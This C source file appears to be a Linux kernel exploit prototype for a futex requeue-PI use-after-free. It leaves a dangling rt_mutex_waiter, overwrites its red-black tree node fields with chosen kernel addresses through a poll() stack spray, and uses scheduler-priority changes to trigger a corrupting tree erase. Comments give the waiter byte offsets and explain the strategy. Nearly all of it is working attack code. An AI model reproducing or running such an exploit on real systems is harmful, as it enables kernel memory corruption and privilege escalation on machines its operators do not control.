/* Drive rb_erase_cached() on waiter->tree_entry -- the field poll covers fully.
 *
 * waiter byte offsets poll can write: +0x00 .. +0x27
 *   tree_entry (24 B) : __rb_parent_color(+0x00) rb_right(+0x08) rb_left(+0x10)
 *   pi_tree[0..16]    : parent_color(+0x18) rb_right(+0x20)
 *
 * The dangling waiter is no longer linked in lock->waiters (remove_waiter
 * dequeued it during the -EDEADLK rollback).  So the erase only happens if the
 * walk re-enqueues it, which needs rt_mutex_enqueue(lock, waiter) in [7], i.e.
 * requeue == true, i.e. waiter_equal() == 0.
 *
 * Since we cannot touch prio/major_only, the lever we DO have is T's own
 * scheduling class: set SCHED_FIFO on T.  Then rt_prio(waiter->prio) differs
 * from rt_prio(task->prio) and the path changes shape.
 *
 * Safety: all three rb_node pointers are real kernel addresses below, so even a
 * wrong branch dereferences mapped memory.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#include "kres.h"
#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_back, g_release;
static uint64_t g_node[3];    /* parent_color, right, left */

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);
    g_back = 1;

    struct pollfd fds[30];
    memset(fds, 0, sizeof fds);
    uint8_t *b = (uint8_t *)fds;
    /* waiter base is payload idx 0xc8 (empirical) */
    *(uint64_t *)(b + 0xc8) = g_node[0];
    *(uint64_t *)(b + 0xd0) = g_node[1];
    *(uint64_t *)(b + 0xd8) = g_node[2];
    poll(fds, 30, 0);

    while (!g_release)
        __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    kres_init();
    uint64_t sysctl = kres_sym("sysctl_bootid");
    printf("[te] slide=%#llx sysctl_bootid=%#llx\n",
           (unsigned long long)kres_slide(), (unsigned long long)sysctl);

    /* parent_color must NOT equal (ulong)&node (that means RB_EMPTY_NODE).
     * Use a real mapped kernel address so a stray deref is survivable. */
    g_node[0] = sysctl ? sysctl : 0xffffff8008080000ULL;
    g_node[1] = 0;
    g_node[2] = 0;
    if (argc > 1) g_node[0] = strtoull(argv[1], NULL, 0);

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;
    printf("[te] node parent_color=%#llx right=0 left=0\n",
           (unsigned long long)g_node[0]);

    pthread_t t, o;
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);

    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[te] requeue=%ld errno=%d\n", r, errno);
    for (int i = 0; i < 400 && !g_back; i++)
        usleep(5000);
    printf("[te] T back=%d\n", g_back);

    /* Try to make waiter_equal() false without touching waiter->prio: put T
     * into SCHED_FIFO so rt_prio(task->prio) deviates from the stale waiter. */
    struct sched_param sp = { .sched_priority = 10 };
    errno = 0;
    int sr = sched_setscheduler(g_tid, SCHED_FIFO, &sp);
    printf("[te] sched_setscheduler(FIFO,10) -> %d errno=%d\n", sr, errno);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[te] SURVIVED\n");
    fflush(stdout);
    g_release = 1;
    return 0;
}
